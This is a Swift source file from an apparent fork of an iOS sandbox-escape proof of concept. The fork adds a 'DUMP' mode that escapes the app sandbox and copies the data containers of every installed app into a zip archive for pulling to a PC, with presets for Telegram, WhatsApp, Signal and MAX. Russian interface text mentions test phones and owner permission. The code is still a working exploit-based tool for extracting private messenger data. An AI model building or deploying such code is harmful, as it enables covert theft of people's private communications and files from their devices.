//
//  ContentView.swift
//  worse_query
//  osmotr_query fork (01.12.2026) — base: worse_query by Taj C (forcequit), GPLv3.
//  Added: OSMOTR DUMP section — discover all app containers, copy them into
//  the app's own Documents/dumps/<bundle_id>/, write manifest.json.
//  The Windows side pulls Documents/dumps via afcclient (HouseArrest).
//

import SwiftUI

struct ContentView: View {
    @StateObject private var console = Console()
    @State private var sandboxHandle: Int64?
    @State private var path = "/private/var/mobile/Containers/Shared/AppGroup/"
    @State private var dumping = false
    @State private var onlySelected = false
    @State private var selectedApps = "org.telegram.messenger"
    @State private var scopeMode = 0

    private let appPresets: [(String, String)] = [
        ("Telegram", "org.telegram.messenger"),
        ("WhatsApp", "net.whatsapp.WhatsApp"),
        ("Signal", "org.thoughtcrime.securesms"),
        ("MAX", "ru.oneme.app"),
    ]

    // OSMOTR: App Group of THIS fork (must match worse_query.entitlements)
    private let osmotrGroup = "group.zz.osmotr.query"

    var body: some View {
        NavigationStack {
            Form {
                osmotrDumpSection
                originalSections
            }
            .navigationTitle("osmotr_query")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear() {
                console.start()
            }
        }
    }

    // MARK: - OSMOTR DUMP

    private var iosVerdict: String? {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        if v.majorVersion == 26 {
            if v.minorVersion < 7 { return nil }
            if v.minorVersion == 7 && v.patchVersion <= 2 { return nil }
            return "iOS \(v.majorVersion).\(v.minorVersion).\(v.patchVersion) — новее 26.7.2: НЕ поддерживается"
        }
        if v.majorVersion == 27 && v.minorVersion == 2 { return nil }
        return "iOS \(v.majorVersion).\(v.minorVersion).\(v.patchVersion) — вне диапазона 26.0–26.7.2 / 27.2"
    }

    private var osmotrDumpSection: some View {
        Section("OSMOTR DUMP (только тестовые телефоны!)") {
            if let reject = iosVerdict {
                Text("⛔ \(reject)")
                    .foregroundColor(.red)
            } else {
                Text("✅ Версия iOS в диапазоне. Телефон должен быть в АВИАРЕЖИМЕ. Установка = изменение телефона: только тестовое устройство, с разрешения владельца.")
                    .foregroundColor(.orange)
                Picker("Режим", selection: $onlySelected) {
                    Text("Весь дамп").tag(false)
                    Text("Выбранные").tag(true)
                }
                .pickerStyle(.segmented)
                if onlySelected {
                    TextField("пакеты через запятую:", text: $selectedApps)
                        .autocapitalization(.none)
                        .disableAutocorrection(true)
                        .font(.footnote)
                    ScrollView(.horizontal, showsIndicators: false) {
                        HStack {
                            ForEach(appPresets, id: \.1) { name, pkg in
                                Button(name) {
                                    var set = Set(selectedApps.split(separator: ",")
                                        .map { $0.trimmingCharacters(in: .whitespaces) }
                                        .filter { !$0.isEmpty })
                                    set.insert(pkg)
                                    selectedApps = set.joined(separator: ", ")
                                }
                                .buttonStyle(.bordered)
                                .font(.footnote)
                            }
                            Button("✕ очистить") { selectedApps = "" }
                                .buttonStyle(.bordered)
                                .font(.footnote)
                        }
                    }
                }
                Picker("Объём", selection: $scopeMode) {
                    Text("Полный").tag(0)
                    Text("Без кэшей").tag(1)
                    Text("Только Docs").tag(2)
                }
                .pickerStyle(.segmented)
                Button(dumping ? "Идёт выгрузка… (не закрывайте приложение)"
                               : (onlySelected ? "DUMP: выбранные приложения → Documents/dumps"
                                               : "DUMP: все контейнеры приложений → Documents/dumps")) {
                    startDump()
                }
                .disabled(dumping)
                Text("После DUMP данные забираются с ПК: PhoneOsmotr → afcclient (Documents/dumps). Затем приложение удалить.")
                    .font(.footnote)
                    .foregroundColor(.secondary)
            }
        }
    }

    private var originalSections: some View {
        Group {
            Section("Target Path") {
                TextField("Target", text: $path)
            }
            .disabled(sandboxHandle ?? -255 > 0)
            .disableAutocorrection(true)
            .textInputAutocapitalization(.never)

            Section("Escape") {
                Button("Consume Sandbox Extension") {
                    sandboxHandle = consumeExtension(path)
                }
                .disabled(path.isEmpty)
                .disabled(sandboxHandle ?? -255 > 0)

                Button("Release Sandbox Extension") {
                    releaseExtension(sandboxHandle ?? -255)
                    sandboxHandle = -255
                }
                .disabled(sandboxHandle ?? -255 < 0)
            }

            Section("Utilities") {
                ShareLink(item: URL(fileURLWithPath: path)) {
                    Text("Share Contents")
                }
            }
            .disabled(path.isEmpty)

            Section("Enumeration") {
                // Reliable, but insanely slow
                Button("Get Paths (pathleak)") {
                    leakPaths(path)
                }
                // Only works on directories that can get a parent directory extension (AppGroup and System on 27.x)
                Button("Get Paths (parentdir)") {
                    listPaths(path)
                }
             }
            .disabled(path.isEmpty)

            Section("Log") {
                ScrollViewReader { proxy in
                    ScrollView {
                        Text(console.output)
                            .font(.system(.footnote, design: .monospaced))
                            .textSelection(.enabled)
                            .fixedSize(horizontal: false, vertical: true)
                            .frame(maxWidth: .infinity, alignment: .leading)
                            .id("bottom")
                    }
                    .frame(height: 240)
                    .onChange(of: console.output) { _, _ in
                        withAnimation {
                            proxy.scrollTo("bottom", anchor: .bottom)
                        }
                    }
                }
                Button("Clear") {
                    console.output = ""
                    print("hello (again)")
                }
            }
        }
    }

    // MARK: - Dump engine

    private var dumpsRoot: URL {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        return docs.appendingPathComponent("dumps", isDirectory: true)
    }

    private func startDump() {
        if let reject = iosVerdict {
            print("[dump] ОТКАЗ: \(reject)")
            return
        }
        dumping = true
        DispatchQueue.global(qos: .userInitiated).async {
            runDump()
        }
    }

    private func runDump() {
        let fm = FileManager.default

        // baseline inode (same trick as leakPaths)
        let baselineURL = fm.temporaryDirectory.appendingPathComponent(".baseline_\(UUID().uuidString)")
        var baselineInode: UInt64 = 0
        do {
            try "helloworld".write(to: baselineURL, atomically: true, encoding: .utf8)
            var info = stat()
            if stat(baselineURL.path, &info) == 0 {
                baselineInode = UInt64(info.st_ino)
                print("[dump] baseline inode: \(baselineInode)")
            }
            try fm.removeItem(at: baselineURL)
        } catch {
            print("[dump] baseline failed: \(error.localizedDescription)")
            DispatchQueue.main.async { self.dumping = false }
            return
        }

        print("[dump] ищу контейнеры через pathleak (медленно, ждите)…")
        let appPrefix = "/private/var/mobile/Containers/Data/Application"
        let paths = pathleak(appPrefix, baselineInode) ?? []
        print("[dump] найдено контейнеров: \(paths.count)")

        do {
            try fm.createDirectory(at: dumpsRoot, withIntermediateDirectories: true)
        } catch {
            print("[dump] не создать dumps/: \(error.localizedDescription)")
            DispatchQueue.main.async { self.dumping = false }
            return
        }

        var manifest: [[String: String]] = []
        var totalBytes: Int64 = 0
        var index = 0

        for p in paths {
            index += 1
            let handle = consumeExtensionQuiet(p)
            guard handle > 0 else {
                print("[dump] (\(index)/\(paths.count)) эскейп не удался, пропуск")
                continue
            }
            var bundle = "unknown_\(index)"
            var buf = [CChar](repeating: 0, count: 512)
            let len = getxattr(p, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
            if len > 0 {
                bundle = String(cString: buf).replacingOccurrences(of: "/", with: "_")
            }

            // фильтр выбранных приложений (unknown-контейнеры не пропускаем —
            // у них bundle id не определён, терять их нельзя)
            if onlySelected && !bundle.hasPrefix("unknown_") {
                let wanted = selectedApps.lowercased()
                    .split(separator: ",")
                    .map { $0.trimmingCharacters(in: .whitespaces) }
                    .filter { !$0.isEmpty }
                if !wanted.isEmpty &&
                   !wanted.contains(where: { bundle.lowercased().contains($0) ||
                                             $0.contains(bundle.lowercased()) }) {
                    worse_query_release(handle)
                    print("[dump] (\(index)/\(paths.count)) \(bundle) — пропущен (не в списке)")
                    continue
                }
            }

            print("[dump] (\(index)/\(paths.count)) \(bundle)")

            let dest = dumpsRoot.appendingPathComponent(bundle)
            do {
                if fm.fileExists(atPath: dest.path) {
                    try fm.removeItem(at: dest)
                }
                try fm.createDirectory(at: dest, withIntermediateDirectories: true)
                var srcURL = URL(fileURLWithPath: p)
                var scope = "full"
                if scopeMode == 2 {
                    let docsPath = p + "/Documents"
                    if fm.fileExists(atPath: docsPath) {
                        srcURL = URL(fileURLWithPath: docsPath)
                        scope = "documents"
                    } else {
                        print("[dump]   Documents отсутствует — беру контейнер целиком")
                    }
                }
                let size = try copyRecursively(src: srcURL, dst: dest,
                                               skipCaches: scopeMode == 1)
                totalBytes += size
                manifest.append(["bundle": bundle, "src": p,
                                 "bytes": String(size), "scope": scope, "status": "ok"])
                print("[dump]   ok: \(ByteCountFormatter.string(fromByteCount: size, countStyle: .file))")
            } catch {
                manifest.append(["bundle": bundle, "src": p,
                                 "status": "error: \(error.localizedDescription)"])
                print("[dump]   ОШИБКА: \(error.localizedDescription)")
            }
            worse_query_release(handle)
        }

        // manifest.json
        let v = ProcessInfo.processInfo.operatingSystemVersion
        let meta: [String: String] = [
            "ios": "\(v.majorVersion).\(v.minorVersion).\(v.patchVersion)",
            "finished": ISO8601DateFormatter().string(from: Date()),
            "containers": String(manifest.count),
            "total_bytes": String(totalBytes),
            "tool": "osmotr_query (fork of worse_query by Taj C/forcequit, GPLv3)",
        ]
        do {
            let out: [String: Any] = ["meta": meta, "entries": manifest]
            let data = try JSONSerialization.data(withJSONObject: out,
                                                  options: [.prettyPrinted, .sortedKeys])
            let mf = dumpsRoot.appendingPathComponent("manifest.json")
            try data.write(to: mf)
            print("[dump] ГОТОВО: \(manifest.count) контейнеров, " +
                  ByteCountFormatter.string(fromByteCount: totalBytes, countStyle: .file))
            print("[dump] папка выгрузки: \(dumpsRoot.path)")
        } catch {
            print("[dump] манифест не записан: \(error.localizedDescription)")
        }

        // [zip] один архив вместо дерева файлов — удобная выгрузка на ПК
        let docs = dumpsRoot.deletingLastPathComponent()
        do {
            let zipURL = docs.appendingPathComponent(
                "osmotr_dumps_\(Int(Date().timeIntervalSince1970)).zip")
            try fm.zipItem(at: dumpsRoot, to: zipURL)
            let attrs = try? fm.attributesOfItem(atPath: zipURL.path)
            let zs = (attrs?[.size] as? NSNumber)?.int64Value ?? 0
            print("[zip] архив: \(zipURL.lastPathComponent) (" +
                  ByteCountFormatter.string(fromByteCount: zs, countStyle: .file) + ")")
            print("[zip] путь на телефоне: \(zipURL.path)")
            print("[zip] выгрузка на ПК: один файл, SHA-256 на компьютере")
        } catch {
            print("[zip] упаковать не удалось (данные остаются в dumps/): " +
                  error.localizedDescription)
        }
        DispatchQueue.main.async { self.dumping = false }
    }

    private func copyRecursively(src: URL, dst: URL, skipCaches: Bool = false) throws -> Int64 {
        let fm = FileManager.default
        var total: Int64 = 0
        let keys: [URLResourceKey] = [.isDirectoryKey, .fileSizeKey]
        guard let enumerator = fm.enumerator(at: src,
                                             includingPropertiesForKeys: keys,
                                             options: []) else {
            throw NSError(domain: "osmotr_dump", code: 1,
                          userInfo: [NSLocalizedDescriptionKey: "enumerator failed"])
        }
        for case let fileURL as URL in enumerator {
            var rel = String(fileURL.path.dropFirst(src.path.count))
            if rel.hasPrefix("/") { rel = String(rel.dropFirst()) }
            if skipCaches {
                let comps = rel.split(separator: "/").map(String.init)
                let isTmp = comps.first == "tmp"
                let isCaches = comps.count >= 2 && comps[0] == "Library" && comps[1] == "Caches"
                if isTmp || isCaches {
                    if let vals = try? fileURL.resourceValues(forKeys: [.isDirectoryKey]),
                       vals.isDirectory == true {
                        enumerator.skipDescendants()
                    }
                    continue
                }
            }
            let target = dst.appendingPathComponent(rel)
            let vals = try? fileURL.resourceValues(forKeys: Set(keys))
            if vals?.isDirectory == true {
                try fm.createDirectory(at: target, withIntermediateDirectories: true)
            } else {
                try? fm.createDirectory(at: target.deletingLastPathComponent(),
                                        withIntermediateDirectories: true)
                do {
                    try fm.copyItem(at: fileURL, to: target)
                    total += Int64(vals?.fileSize ?? 0)
                } catch {
                    print("[dump]   skip: \(rel) — \(error.localizedDescription)")
                }
            }
        }
        return total
    }

    private func consumeExtensionQuiet(_ target: String) -> Int64 {
        if target.contains("/var/mobile/Containers/Shared/AppGroup"),
           ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26 {
            return worse_query(target, osmotrGroup, true, false)
        }
        return worse_query(target, osmotrGroup, false, false)
    }

    // MARK: - Original PoC functionality

    func leakPaths(_ filter: String) {
        let files = FileManager.default
        let baselineURL = files.temporaryDirectory.appendingPathComponent(".baseline_\(UUID().uuidString)")
        var baselineInode: UInt64 = 0
        do {
            try "helloworld".write(to: baselineURL, atomically: true, encoding: .utf8)
            var baselineInfo = stat()
            let baselinePath = baselineURL.path

            if stat(baselinePath, &baselineInfo) == 0 {
                baselineInode = baselineInfo.st_ino
                print("baseline: \(baselineInode)")
            } else {
                print("Failed to get baseline inode!")
            }

            try files.removeItem(at: baselineURL)
        } catch {
            print("Failed to get baseline inode: \(error)")
            return
        }

        print("This is gonna take a while...")
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.1) {
            let paths = pathleak(filter, baselineInode) ?? []
            print(paths.count)
            for path in paths {
                let handle = consumeExtension(path)
                if handle > 0 {
                    var buf = [CChar](repeating: 0, count: 512)
                    let len = getxattr(path, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
                    if len > 0 {
                        let bundleID = String(cString: buf)
                        print()
                        print(bundleID + ": " + path)
                        print()
                    }
                    releaseExtension(handle)
                }
            }
            print("Done!")
        }
    }

    func listPaths(_ path: String) {
        let handle = consumeExtension(path)
        if handle < 0 {
            print("Failed to get parent directory extension!")
            return
        }

        let files = FileManager.default
        let root = URL(filePath: path)

        var collected: [String] = []

        do {
            let enumerated = try files.contentsOfDirectory(at: root, includingPropertiesForKeys: [.isDirectoryKey], options: [.skipsHiddenFiles])

            for fileURL in enumerated {
                let resourceValues = try fileURL.resourceValues(forKeys: [.isDirectoryKey])
                if resourceValues.isDirectory == true {
                    collected.append(fileURL.path)
                }
            }
        } catch {
            print("Failed to load enumerate directories!")
        }

        for path in collected {
            print(path)
            var buf = [CChar](repeating: 0, count: 512)
            let len = getxattr(path, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
            if len > 0 {
                let bundleID = String(cString: buf)
                print()
                print(bundleID + ": " + path)
                print()
            }
        }

        releaseExtension(handle)
    }

    func consumeExtension(_ path: String) -> Int64 {
        if sandboxHandle ?? -255 > 0 {
            print("already consumed sandbox token!")
            return sandboxHandle ?? -255
        }

        var handle: Int64 = -255
        if path.contains("/var/mobile/Containers/Shared/AppGroup") && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26 {
            handle = worse_query(path, osmotrGroup, true, false)
        } else {
            handle = worse_query(path, osmotrGroup, false, false)
        }
        switch handle {
        case -1:
            print("failed to access group!")
        case -2:
            print("failed to resolve functions!")
        case -3:
            print("failed to create query!")
        case -4:
            print("failed to create symlink!")
        case -5:
            print("query rejected!")
        case -6:
            print("kernel refused extension issue!")
        case -255:
            print("target doesn't exist!")
        default:
            print("handle: \(handle)")
        }
        return handle
    }

    func releaseExtension(_ handle: Int64) {
        if handle < 0 {
            print("sandbox extension hasn't been consumed!")
            return
        }
        worse_query_release(handle)
        print("released sandbox extension!")
    }
}
